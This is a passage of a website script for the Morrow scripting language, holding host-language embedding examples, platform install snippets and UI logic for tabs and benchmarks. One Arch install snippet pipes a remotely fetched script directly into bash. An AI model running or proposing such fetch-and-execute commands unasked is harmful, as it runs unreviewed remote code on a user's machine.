<span class="tok-fn">print</span>(result.value, result.stats.fuel_used)`,
      raw: `import asyncio, morrow

with morrow.SourceSet() as sources:
    sources.add("host", "pub extern fn lookup(key: String) -> Int\\n")
    sources.add("main", main_source)
    program = sources.compile("main")  # raises morrow.CompileError

linker = morrow.Linker()

@linker.bind("host.lookup")
async def lookup(key: str) -> int:
    await asyncio.sleep(0.1)
    return 41

instance = linker.instantiate(program)
result = asyncio.run(instance.call_async("f", slice_fuel=1_000))
print(result.value, result.stats.fuel_used)`
    },
    swift: {
      code: `<span class="tok-kw">import</span> Morrow

<span class="tok-kw">let</span> sources = <span class="tok-kw">try</span> <span class="tok-ty">SourceSet</span>()
<span class="tok-kw">try</span> sources.<span class="tok-fn">add</span>(<span class="tok-str">"host"</span>, <span class="tok-str">"pub extern fn lookup(key: String) -&gt; Int\\n"</span>)
<span class="tok-kw">try</span> sources.<span class="tok-fn">add</span>(<span class="tok-str">"main"</span>, mainSource)
<span class="tok-kw">let</span> program = <span class="tok-kw">try</span> sources.<span class="tok-fn">compile</span>(root: <span class="tok-str">"main"</span>)

<span class="tok-kw">let</span> linker = <span class="tok-kw">try</span> <span class="tok-ty">Linker</span>()
<span class="tok-kw">try</span> linker.<span class="tok-fn">bindAsync</span>(<span class="tok-str">"host.lookup"</span>) { args <span class="tok-kw">in</span>
    <span class="tok-kw">try await</span> Task.<span class="tok-fn">sleep</span>(nanoseconds: <span class="tok-num">1_000</span>)
    <span class="tok-kw">return</span> .<span class="tok-fn">int</span>(<span class="tok-num">41</span>)
}
<span class="tok-kw">let</span> instance = <span class="tok-kw">try</span> linker.<span class="tok-fn">instantiate</span>(program)

<span class="tok-kw">let</span> vm = <span class="tok-kw">try</span> <span class="tok-ty">Vm</span>()
<span class="tok-kw">let</span> outcome = <span class="tok-kw">try await</span> vm.<span class="tok-fn">callAsync</span>(instance, <span class="tok-str">"f"</span>, limits: <span class="tok-ty">Limits</span>(fuel: <span class="tok-num">10_000</span>))`,
      raw: `import Morrow

let sources = try SourceSet()
try sources.add("host", "pub extern fn lookup(key: String) -> Int\\n")
try sources.add("main", mainSource)
let program = try sources.compile(root: "main")

let linker = try Linker()
try linker.bindAsync("host.lookup") { args in
    try await Task.sleep(nanoseconds: 1_000)
    return .int(41)
}
let instance = try linker.instantiate(program)

let vm = try Vm()
let outcome = try await vm.callAsync(instance, "f", limits: Limits(fuel: 10_000))`
    },
    csharp: {
      code: `<span class="tok-kw">using</span> Morrow;

<span class="tok-kw">using var</span> sources = <span class="tok-kw">new</span> <span class="tok-ty">SourceSet</span>();
sources.<span class="tok-fn">Add</span>(<span class="tok-str">"host"</span>, <span class="tok-str">"pub extern fn double_value(n: Int) -&gt; Int\\n"</span>);
sources.<span class="tok-fn">Add</span>(<span class="tok-str">"main"</span>, <span class="tok-str">"import host\\npub fn run(n: Int) -&gt; Int { host.double_value(n) }\\n"</span>);
<span class="tok-kw">using var</span> program = sources.<span class="tok-fn">Compile</span>(<span class="tok-str">"main"</span>);

<span class="tok-kw">using var</span> linker = <span class="tok-kw">new</span> <span class="tok-ty">Linker</span>();
linker.<span class="tok-fn">Bind</span>(<span class="tok-str">"host.double_value"</span>, args =&gt; args[<span class="tok-num">0</span>].<span class="tok-fn">AsInt</span>() * <span class="tok-num">2</span>);
<span class="tok-kw">using var</span> instance = linker.<span class="tok-fn">Instantiate</span>(program);
<span class="tok-kw">using var</span> vm = <span class="tok-kw">new</span> <span class="tok-ty">Vm</span>();

<span class="tok-kw">var</span> result = instance.<span class="tok-fn">Call</span>(vm, <span class="tok-str">"run"</span>, <span class="tok-kw">new</span> <span class="tok-ty">MorrowValue</span>[] { <span class="tok-num">21</span> }); <span class="tok-cm">// 42</span>`,
      raw: `using Morrow;

using var sources = new SourceSet();
sources.Add("host", "pub extern fn double_value(n: Int) -> Int\\n");
sources.Add("main", "import host\\npub fn run(n: Int) -> Int { host.double_value(n) }\\n");
using var program = sources.Compile("main");

using var linker = new Linker();
linker.Bind("host.double_value", args => args[0].AsInt() * 2);
using var instance = linker.Instantiate(program);
using var vm = new Vm();

var result = instance.Call(vm, "run", new MorrowValue[] { 21 }); // 42`
    },
    java: {
      code: `<span class="tok-kw">import</span> java.util.List;
<span class="tok-kw">import</span> org.morrowlang.*;

<span class="tok-kw">try</span> (<span class="tok-ty">SourceSet</span> sources = <span class="tok-kw">new</span> <span class="tok-ty">SourceSet</span>().<span class="tok-fn">add</span>(<span class="tok-str">"host"</span>, host).<span class="tok-fn">add</span>(<span class="tok-str">"main"</span>, main);
     <span class="tok-ty">Program</span> program = sources.<span class="tok-fn">compile</span>(<span class="tok-str">"main"</span>);
     <span class="tok-ty">Linker</span> linker = <span class="tok-kw">new</span> <span class="tok-ty">Linker</span>()) {
    linker.<span class="tok-fn">bind</span>(<span class="tok-str">"host.lookup"</span>, args -&gt; <span class="tok-ty">MorrowValue</span>.<span class="tok-fn">of</span>(<span class="tok-num">41L</span>));
    <span class="tok-kw">try</span> (<span class="tok-ty">Instance</span> instance = linker.<span class="tok-fn">instantiate</span>(program); <span class="tok-ty">Vm</span> vm = <span class="tok-kw">new</span> <span class="tok-ty">Vm</span>()) {
        <span class="tok-ty">Outcome</span> out = instance.<span class="tok-fn">call</span>(vm, <span class="tok-str">"f"</span>, List.<span class="tok-fn">of</span>(), <span class="tok-ty">Limits</span>.DEFAULT.<span class="tok-fn">withFuel</span>(<span class="tok-num">10_000</span>));
        System.out.<span class="tok-fn">println</span>(out.<span class="tok-fn">value</span>()); <span class="tok-cm">// IntVal[value=42], zero JNI (Java 22+ FFM)</span>
    }
}`,
      raw: `import java.util.List;
import org.morrowlang.*;

try (SourceSet sources = new SourceSet().add("host", host).add("main", main);
     Program program = sources.compile("main");
     Linker linker = new Linker()) {
    linker.bind("host.lookup", args -> MorrowValue.of(41L));
    try (Instance instance = linker.instantiate(program); Vm vm = new Vm()) {
        Outcome out = instance.call(vm, "f", List.of(), Limits.DEFAULT.withFuel(10_000));
        System.out.println(out.value()); // IntVal[value=42], zero JNI (Java 22+ FFM)
    }
}`
    },
    js: {
      code: `<span class="tok-kw">import</span> { <span class="tok-ty">Morrow</span> } <span class="tok-kw">from</span> <span class="tok-str">"@morrow-lang/morrow"</span>;

<span class="tok-kw">const</span> runtime = <span class="tok-kw">await</span> <span class="tok-ty">Morrow</span>.<span class="tok-fn">load</span>(); <span class="tok-cm">// zero-import WASM: Node, Bun, Deno, browsers</span>
<span class="tok-kw">const</span> program = runtime.<span class="tok-fn">compile</span>({
  host: <span class="tok-str">"pub extern fn lookup(key: String) -&gt; Int"</span>,
  main: <span class="tok-str">"import host\\npub fn f() -&gt; Int { host.lookup(\\"a\\") + 1 }"</span>,
});

<span class="tok-kw">const</span> { value, fuelUsed } = <span class="tok-kw">await</span> program.<span class="tok-fn">call</span>(<span class="tok-str">"f"</span>, [], {
  hosts: { <span class="tok-str">"host.lookup"</span>: <span class="tok-kw">async</span> (key) =&gt; <span class="tok-num">41</span> },
  limits: { fuel: <span class="tok-num">10_000</span> },
});
program.<span class="tok-fn">dispose</span>();`,
      raw: `import { Morrow } from "@morrow-lang/morrow";

const runtime = await Morrow.load(); // zero-import WASM: Node, Bun, Deno, browsers
const program = runtime.compile({
  host: "pub extern fn lookup(key: String) -> Int",
  main: "import host\\npub fn f() -> Int { host.lookup(\\"a\\") + 1 }",
});

const { value, fuelUsed } = await program.call("f", [], {
  hosts: { "host.lookup": async (key) => 41 },
  limits: { fuel: 10_000 },
});
program.dispose();`
    },
    c: {
      lang: "c",
      raw: `#include "morrow.h"

morrow_sources *sources = morrow_sources_new();
morrow_sources_add(sources, str_of("main"), str_of(main_source));

morrow_program *program = NULL;
morrow_diagnostics *diags = NULL;
morrow_compile(sources, str_of("main"), &program, &diags);

morrow_linker *linker = morrow_linker_new();
morrow_linker_defer(linker, str_of("host.echo"));
morrow_instance *instance = NULL;
morrow_linker_instantiate(linker, program, &instance);

/* NULL limits = defaults; then morrow_vm_resume / morrow_vm_provide in a loop */
morrow_vm *vm = morrow_vm_new();
morrow_trap *trap = NULL;
morrow_vm_start(vm, instance, str_of("main"), NULL, 0, NULL, &trap);`
    },
    odin: {
      lang: "odin",
      raw: `import morrow "./odin"

lookup :: proc(userdata: rawptr, args: []morrow.Value, allocator: mem.Allocator) -> (morrow.Value, string, bool) {
    key := args[0].(string)
    if len(key) == 0 { return morrow.Unit{}, "lookup needs a key", true }
    return i64(41), "", false
}

sources := morrow.sources_new()
defer morrow.sources_destroy(&sources)
morrow.sources_add(sources, "host", "pub extern fn lookup(key: String) -> Int\\n")
morrow.sources_add(sources, "main", "import host\\npub fn f() -> Int { host.lookup(\\"a\\") + 1 }\\n")

compiled := morrow.sources_compile(sources, "main")
defer morrow.program_destroy(&compiled.program)

linker := morrow.linker_new()
defer morrow.linker_destroy(&linker)
morrow.linker_bind(&linker, "host.lookup", lookup, nil)`
    },
    crystal: {
      lang: "crystal",
      raw: `require "./crystal/src/morrow"

sources = Morrow::SourceSet.new({
  "host" => "pub extern fn lookup(key: String) -> Int\\n",
  "main" => "import host\\npub fn f() -> Int { host.lookup(\\"a\\") + 1 }\\n",
})
program = sources.compile("main")
sources.close

linker = Morrow::Linker.new
linker.bind("host.lookup") do |args|
  raise Morrow::HostCallError.new("empty key") if args[0].as_s.empty?
  Morrow::Value.int(41_i64)
end

instance = linker.instantiate(program)
result = instance.call("f", limits: Morrow::Limits.new(fuel: 10_000_u64))
puts "#{result.value.as_i64} (fuel: #{result.stats.fuel_used})"`
    },
    ruby: {
      lang: "ruby",
      raw: `$LOAD_PATH.unshift("ruby/lib")
require "morrow" # stdlib Fiddle only, zero gems

program = Morrow::SourceSet.open(
  "host" => "pub extern fn lookup(key: String) -> Int\\n",
  "main" => "import host\\npub fn f() -> Int { host.lookup(\\"a\\") + 1 }\\n"
) { |sources| sources.compile("main") }

linker = Morrow::Linker.new
linker.bind("host.lookup") do |key|
  raise Morrow::HostCallError.new("empty key") if key.empty?
  41
end

instance = linker.instantiate(program)
result = instance.call("f", limits: Morrow::Limits.new(fuel: 10_000))
puts "#{result.value} (fuel: #{result.stats.fuel_used})"`
    },
    julia: {
      lang: "julia",
      raw: `include("julia/src/Morrow.jl")
using .Morrow # stdlib ccall + Libdl only, zero packages

sources = SourceSet(Dict(
    "host" => "pub extern fn lookup(key: String) -> Int\\n",
    "main" => "import host\\npub fn f() -> Int { host.lookup(\\"a\\") + 1 }\\n",
))
program = compile(sources, "main")
close(sources)

linker = Linker()
bind!(linker, "host.lookup", key -> isempty(key) ? throw(HostCallError("empty")) : 41)

instance = instantiate(linker, program)
result = call_export(instance, "f"; limits = Limits(fuel = 10_000))
println("$(result.value) (fuel: $(result.stats.fuel_used))")`
    },
    ada: {
      lang: "ada",
      raw: `with Ada.Text_IO, Morrow; use Morrow;

procedure Main is
   Sources : Source_Set;
   Lnk     : Linker;
   Machine : Vm; -- Limited_Controlled RAII, zero C callbacks
begin
   Add (Sources, "host", "pub extern fn lookup(key: String) -> Int" & ASCII.LF);
   Add (Sources, "main", "import host" & ASCII.LF & "pub fn f() -> Int { host.lookup(""a"") + 1 }");
   declare
      Compiled : constant Compile_Result := Compile (Sources, "main");
   begin
      Defer_Extern (Lnk, "host.lookup");
      declare
         Inst    : constant Instance := Instantiate (Lnk, Compiled.Prog);
         Started : constant Start_Result := Start (Machine, Inst, "f", No_Args, Default_Limits);
      begin
         -- Step with Resume / Provide in a loop until Step_Done
      end;
   end;
end Main;`
    },
    d: {
      lang: "d",
      raw: `import morrow;
import std.stdio : writeln;

auto sources = SourceSet.create();
sources.add("host", "pub extern fn lookup(key: String) -> Int\\n");
sources.add("main", "import host\\npub fn f() -> Int { host.lookup(\\"a\\") + 1 }\\n");
auto program = sources.compile("main");

auto linker = Linker.create();
linker.bind("host.lookup", (const(ValueRef)[] args) {
    if (args[0].asStr() != "a") throw new HostCallException("unknown key");
    return Value.integer(41);
});

auto instance = linker.instantiate(program);
auto vm = Vm.create();
auto outcome = vm.call(instance, "f", [], Limits(100_000, 1024 * 1024, 64));
writeln(outcome.value.asInt(), " (fuel ", outcome.stats.fuelUsed, ")");`
    },
    nim: {
      lang: "nim",
      raw: `import std/options, morrow

var sources = newSourceSet()
sources.add("host", "pub extern fn lookup(key: String) -> Int\\n")
sources.add("main", "import host\\npub fn f() -> Int { host.lookup(\\"a\\") + 1 }\\n")
let program = sources.compile("main")

var linker = newLinker()
linker.bindHost("host.lookup", proc(args: openArray[ValueRef]): Value =
  if args[0].asStr() != "a": raise newException(HostCallError, "unknown key")
  newInt(41)
)

let instance = linker.instantiate(program)
var vm = newVm()
let outcome = vm.call(instance, "f", [], some(defaultLimits()))
echo outcome.value.view().asInt(), " (fuel ", outcome.stats.fuelUsed, ")"`
    }
  };

  const INSTALL_SNIPPETS = {
    homebrew: `# macOS (Apple Silicon & Intel) and Linux (ARM64 & x86_64)
brew install niklas-heer/tap/morrow
morrow --version`,
    arch: `# Add the signed [nheer] pacman repo once (Arch Linux and Omarchy)
curl -fsSL https://raw.githubusercontent.com/niklas-heer/arch-repo/main/scripts/install-repo.sh | bash

# Install Morrow (CLI, LSP, C/C++ headers, libmorrow_ffi, and std/*.mr)
omarchy pkg add morrow       # on Omarchy
sudo pacman -Syu nheer/morrow # on Arch Linux`,
    nix: `# Run directly without installing
nix run github:morrow-lang/morrow -- run -e '1 + 2'

# Or install into your profile
nix profile install github:morrow-lang/morrow`,
    linux_x64: `curl -fsSL https://github.com/morrow-lang/morrow/releases/download/v0.7.0/morrow-0.7.0-x86_64-unknown-linux-gnu.tar.gz | tar -xz
./morrow-0.7.0-x86_64-unknown-linux-gnu/bin/morrow --version`,
    macos_arm: `curl -fsSL https://github.com/morrow-lang/morrow/releases/download/v0.7.0/morrow-0.7.0-aarch64-apple-darwin.tar.gz | tar -xz
./morrow-0.7.0-aarch64-apple-darwin/bin/morrow --version`,
    windows: `Invoke-WebRequest -Uri https://github.com/morrow-lang/morrow/releases/download/v0.7.0/morrow-0.7.0-x86_64-pc-windows-msvc.zip -OutFile morrow.zip
Expand-Archive morrow.zip -DestinationPath .
.\\morrow-0.7.0-x86_64-pc-windows-msvc\\bin\\morrow.exe --version`,
    cargo: `git clone --branch v0.7.0 https://github.com/morrow-lang/morrow.git
cd morrow && cargo build --release -p morrow-cli
./target/release/morrow run examples/hello.mr`
  };

  // One-line commands for the install bar in the hero. The full list is INSTALL_SNIPPETS.
  const INSTALL_QUICK = {
    brew: "brew install niklas-heer/tap/morrow",
    nix: "nix profile install github:morrow-lang/morrow"
  };

  if (typeof module === "object" && module && module.exports) {
    module.exports.SCENARIOS = SCENARIOS;
    module.exports.BENCH_RESULTS = BENCH_RESULTS;
  }
  if (typeof document === "undefined") return;

  function wireCopy(btn, getText) {
    if (!btn) return;
    btn.addEventListener("click", async () => {
      try {
        await navigator.clipboard.writeText(getText());
        const prev = btn.textContent;
        btn.textContent = "Copied";
        setTimeout(() => { btn.textContent = prev; }, 1400);
      } catch {
        // Clipboard unavailable
      }
    });
  }

  // Hero snippet tabs
  let activeHero = "completer";
  const heroCode = document.getElementById("hero-code");
  const heroOutLabel = document.getElementById("hero-out-label");
  const heroOut = document.getElementById("hero-out");
  function renderHero(key) {
    activeHero = key;
    const item = HERO_SNIPPETS[key];
    if (!item) return;
    heroCode.innerHTML = item.code;
    heroOutLabel.textContent = item.outputLabel;
    // Labels that show a literal shell command keep their case.
    heroOutLabel.classList.toggle("cmd", item.outputLabel.startsWith("$"));
    heroOut.innerHTML = item.output;
    document.querySelectorAll("[data-hero-tab]").forEach((b) => {
      b.classList.toggle("active", b.dataset.heroTab === key);
    });
  }
  document.querySelectorAll("[data-hero-tab]").forEach((btn) => {
    btn.addEventListener("click", () => renderHero(btn.dataset.heroTab));
  });
  wireCopy(document.getElementById("copy-hero"), () => HERO_SNIPPETS[activeHero].raw);
  renderHero("completer");

  // Hero install bar: brew / nix switch and copy
  let activeQuick = "brew";
  const quickCmd = document.getElementById("qi-cmd");
  function renderQuick(key) {
    if (!INSTALL_QUICK[key] || !quickCmd) return;
    activeQuick = key;
    quickCmd.textContent = INSTALL_QUICK[key];
    quickCmd.scrollLeft = 0;
    document.querySelectorAll("[data-quick]").forEach((b) => {
      const on = b.dataset.quick === key;
      b.classList.toggle("active", on);
      b.setAttribute("aria-pressed", String(on));
    });
  }
  document.querySelectorAll("[data-quick]").forEach((btn) => {
    btn.addEventListener("click", () => renderQuick(btn.dataset.quick));
  });
  wireCopy(document.getElementById("copy-quick"), () => INSTALL_QUICK[activeQuick]);
  renderQuick("brew");

  // Launch film. Without this script the video keeps its native controls. With it, a
  // play overlay covers the poster until playback starts, then the controls take over.
  const filmVideo = document.getElementById("film-video");
  const filmPlay = document.getElementById("film-play");
  const filmFrame = document.getElementById("film-frame");
  function playFilm() {
    if (!filmVideo) return;
    const started = filmVideo.play();
    if (started && typeof started.catch === "function") started.catch(() => {});
  }
  if (filmVideo && filmPlay) {
    filmVideo.controls = false;
    filmPlay.hidden = false;
    filmPlay.addEventListener("click", playFilm);
    filmVideo.addEventListener("play", () => {
      filmPlay.hidden = true;
      filmVideo.controls = true;
    });
  }
  const watchFilm = document.getElementById("watch-film");
  if (watchFilm && filmVideo && filmFrame) {
    watchFilm.addEventListener("click", (ev) => {
      ev.preventDefault();
      const calm = window.matchMedia("(prefers-reduced-motion: reduce)").matches;
      filmFrame.scrollIntoView({ behavior: calm ? "auto" : "smooth", block: "center" });
      playFilm();
    });
  }

  // Benchmark explorer, built from BENCH_RESULTS
  const benchBars = document.getElementById("bench-bars");
  const benchNote = document.getElementById("bench-note");
  const benchLog = document.getElementById("bench-log");
  let activeBench = "startup";

  function fmtNum(v) {
    if (v >= 100) return v.toLocaleString("en-US", { maximumFractionDigits: 1 });
    if (v >= 10) return v.toFixed(2);
    return v.toFixed(v < 0.1 ? 3 : 2).replace(/0$/, "");
  }

  function fmtRatio(r) {
    if (r >= 100) return Math.round(r).toLocaleString("en-US");
    return r >= 10 ? r.toFixed(0) : r.toFixed(1);
  }

  function benchRows(key) {
    const view = BENCH_VIEWS[key];
    if (view.rows) {
      const morrowKiB = BENCH_RESULTS.footprint.morrow_vm_only_delta / 1024;
      return view.rows.map((r) => {
        const bytes = BENCH_RESULTS.footprint[r.key];
        const kib = bytes / 1024;
        const ratio = kib / morrowKiB;
        const cmp = r.key === "morrow_vm_only_delta" ? "baseline" : `${ratio.toFixed(1)}x the Morrow VM`;
        return { name: r.name, sub: r.sub, cls: r.cls, val: kib, label: `${Math.round(kib).toLocaleString("en-US")} KiB`, small: `${bytes.toLocaleString("en-US")} B, ${cmp}` };
      });
    }
    const data = BENCH_RESULTS.workloads[view.workload];
    const morrow = data.morrow[0];
    return Object.keys(view.subs).filter((e) => data[e]).map((e) => {
      const [p50, p95] = data[e];
      let cmp = `p95 ${fmtNum(p95)} us`;
      if (e !== "morrow" && e !== "morrow_stepped" && e !== "rust") {
        const ratio = p50 / morrow;
        cmp += ratio >= 1 ? `, Morrow ${fmtRatio(ratio)}x faster` : `, ${fmtRatio(1 / ratio)}x faster than Morrow`;
      }
      return { name: ENGINES[e].name, sub: view.subs[e], cls: ENGINES[e].cls, val: p50, label: `${fmtNum(p50)} us`, small: cmp, morrow: e === "morrow" };
    });
  }

  function renderBench(key) {
    if (!BENCH_VIEWS[key] || !benchBars) return;
    activeBench = key;
    const rows = benchRows(key);
    const log = benchLog && benchLog.checked;
    const max = Math.max(...rows.map((r) => r.val));
    const min = Math.min(...rows.map((r) => r.val));
    benchBars.innerHTML = rows.map((row) => {
      const pct = log
        ? (Math.log10(row.val / min * 10) / Math.log10(max / min * 10)) * 100
        : (row.val / max) * 100;
      return `
        <div class="bar-row${row.morrow ? " is-morrow" : ""}">
          <div class="bar-name">${row.name}<small>${row.sub}</small></div>
          <div class="bar-track"><div class="bar-fill ${row.cls}" style="width: ${Math.max(1.2, pct).toFixed(2)}%"></div></div>
          <div class="bar-val">${row.label}<small>${row.small}</small></div>
        </div>
      `;
    }).join("");
    const measured = BENCH_RESULTS.measured.slice(0, 10);
    benchNote.innerHTML = `${BENCH_VIEWS[key].note} <span class="bench-meta">${key === "footprint" ? "Stripped builds" : "p50 of warmed runs"}, measured ${measured} on ${BENCH_RESULTS.machine}.</span> <a href="https://github.com/morrow-lang/morrow/tree/main/benchmarks" target="_blank" rel="noopener">Inspect benchmarks/ &rarr;</a>`;
    document.querySelectorAll("[data-bench-tab]").forEach((b) => {
      b.classList.toggle("active", b.dataset.benchTab === key);
    });
  }
  document.querySelectorAll("[data-bench-tab]").forEach((btn) => {
    btn.addEventListener("click", () => renderBench(btn.dataset.benchTab));
  });
  if (benchLog) benchLog.addEventListener("change", () => renderBench(activeBench));
  renderBench("startup");

  // "Why Morrow over Lua and Rhai?" scenario switcher
  function escHtml(s) {
    return String(s).replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;").replace(/"/g, "&quot;").replace(/'/g, "&#39;");
  }

  function highlightCode(code, lang) {
    if (window.MorrowHighlight) return window.MorrowHighlight.highlight(code, lang);
    return escHtml(code);
  }

  function highlightOut(text) {
    if (window.MorrowHighlight) return window.MorrowHighlight.highlightOutput(text);
    return escHtml(text);
  }

  const vsPills = document.getElementById("vs-pills");
  const vsGrid = document.getElementById("vs-grid");
  const vsTrade = document.getElementById("vs-tradeoff");
  const vsTry = document.getElementById("vs-try");

  function vsCard(engine, cls, label, col) {
    const lang = engine === "morrow" && col.code.includes("inst.start") ? "rust"
      : engine === "morrow" && col.code.startsWith("$ ") ? "sh"
      : engine;
    const out = col.output ? `<div class="vs-out">${highlightOut(col.output)}</div>` : "";
    const outcome = col.outcome ? `<p>${escHtml(col.outcome)}</p>` : "";
    return `
      <article class="vs-card${col.tone === "good" ? " good" : ""}">
        <header><span class="vs-engine ${cls}">${label}</span><span class="vs-badge ${col.tone}">${escHtml(col.badge)}</span></header>
        <pre class="code-body">${highlightCode(col.code, lang)}</pre>
        ${out}${outcome}
      </article>`;
  }

  function renderScenario(id) {
    const s = SCENARIOS.find((x) => x.id === id);
    if (!s || !vsGrid) return;
    vsGrid.innerHTML = vsCard("lua", "lua", "Lua 5.5", s.lua) + vsCard("rhai", "rhai", "Rhai 1.27", s.rhai) + vsCard("morrow", "morrow", "Morrow 0.7", s.morrow);
    vsTrade.innerHTML = `<strong>Honest trade-off:</strong> ${escHtml(s.tradeoff)}`;
    vsTry.href = s.playground;
    vsTry.textContent = s.playground.startsWith("/sandbox.html")
      ? "Try this attack in the Sandbox \u2192"
      : "Try this live in Playground \u2192";
    vsPills.querySelectorAll("[data-vs]").forEach((b) => {
      const on = b.dataset.vs === id;
      b.classList.toggle("active", on);
      b.setAttribute("aria-selected", String(on));
    });
  }

  if (vsPills) {
    vsPills.innerHTML = SCENARIOS.map((s, i) => `<button class="vs-pill" type="button" role="tab" data-vs="${s.id}"><span>${i + 1}</span>${escHtml(s.title)}</button>`).join("");
    vsPills.querySelectorAll("[data-vs]").forEach((b) => b.addEventListener("click", () => renderScenario(b.dataset.vs)));
    renderScenario(SCENARIOS[0].id);
  }

  // Embedding language picker. EMBED_FILES gives each host the file name shown in the
  // code window bar and the docs.html anchor of its full embedding guide.
  const EMBED_FILES = {
    rust: ["host.rs", "rust"],
    c: ["host.c", "c"],
    cpp: ["host.cpp", "cpp"],
    zig: ["host.zig", "zig"],
    odin: ["host.odin", "odin"],
    d: ["host.d", "d"],
    nim: ["host.nim", "nim"],
    ada: ["host.adb", "ada"],
    go: ["host.go", "go"],
    swift: ["host.swift", "swift"],
    csharp: ["Host.cs", "csharp"],
    java: ["Host.java", "java"],
    crystal: ["host.cr", "crystal"],
    python: ["host.py", "python"],
    ruby: ["host.rb", "ruby"],
    julia: ["host.jl", "julia"],
    js: ["host.ts", "javascript"]
  };
  let activeEmbed = "rust";
  const embedCode = document.getElementById("embed-code");
  const embedFile = document.getElementById("embed-file");
  const embedDocs = document.getElementById("embed-docs");
  function renderEmbed(key) {
    const item = EMBED_SNIPPETS[key];
    if (!item || !embedCode) return;
    activeEmbed = key;
    embedCode.innerHTML = item.code || highlightCode(item.raw, item.lang || key);
    const [file, anchor] = EMBED_FILES[key] || [key, "embedding"];
    if (embedFile) embedFile.textContent = file;
    if (embedDocs) embedDocs.href = `/docs.html#${anchor}`;
    document.querySelectorAll("[data-embed-tab]").forEach((b) => {
      const on = b.dataset.embedTab === key;
      b.classList.toggle("active", on);
      b.setAttribute("aria-pressed", String(on));
    });
  }
  document.querySelectorAll("[data-embed-tab]").forEach((btn) => {
    btn.addEventListener("click", () => renderEmbed(btn.dataset.embedTab));
  });
  wireCopy(document.getElementById("copy-embed"), () => EMBED_SNIPPETS[activeEmbed].raw);
  renderEmbed("rust");

  // Install tabs
  let activeInstall = "homebrew";
  const installCode = document.getElementById("install-code");
  function renderInstall(key) {
    activeInstall = key;
    if (!installCode) return;
    const raw = INSTALL_SNIPPETS[key] || "";
    installCode.innerHTML = highlightCode(raw, "sh");
    document.querySelectorAll("[data-install-tab]").forEach((b) => {
      b.classList.toggle("active", b.dataset.installTab === key);
    });
  }
  document.querySelectorAll("[data-install-tab]").forEach((btn) => {
    btn.addEventListener("click", () => renderInstall(btn.dataset.installTab));
  });
  wireCopy(document.getElementById("copy-install"), () => INSTALL_SNIPPETS[activeInstall]);
  renderInstall("homebrew");

  // Highlight any inline .mini-cmd blocks tagged with data-lang
  document.querySelectorAll(".mini-cmd[data-lang]").forEach((el) => {
    el.innerHTML = highlightCode(el.textContent, el.dataset.lang);
  });
})();
